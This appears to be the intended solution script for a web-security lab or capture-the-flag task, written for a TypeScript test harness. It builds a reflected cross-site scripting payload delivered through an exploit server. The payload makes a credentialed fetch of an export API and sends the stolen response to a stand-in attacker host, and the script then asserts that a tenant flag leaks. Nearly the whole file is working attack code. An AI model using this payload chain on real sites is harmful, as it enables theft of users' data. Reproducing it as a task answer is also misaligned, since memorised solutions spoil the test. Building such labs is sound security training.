import { assert, type Ctx } from '../../cli/harness.ts';
const deliver = async (c: Awaited<ReturnType<Ctx['enter']>>, page: string, url?: string) => {
  await c.post('/exploit-server', { html: page });
  return c.post('/exploit-server/deliver', url ? { url } : {});
};
const code =
  "fetch('https://app.northwind.example/api/export',{credentials:'include'}).then(x=>x.text()).then(t=>fetch('https://exploit.attacker.example/c?'+t,{mode:'no-cors'}))";

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  const r = await deliver(
    c,
    '<script>location.href="https://status.northwind.example/?msg=' +
      encodeURIComponent('<img src=x onerror="' + code + '">') +
      '"</script>',
  );
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
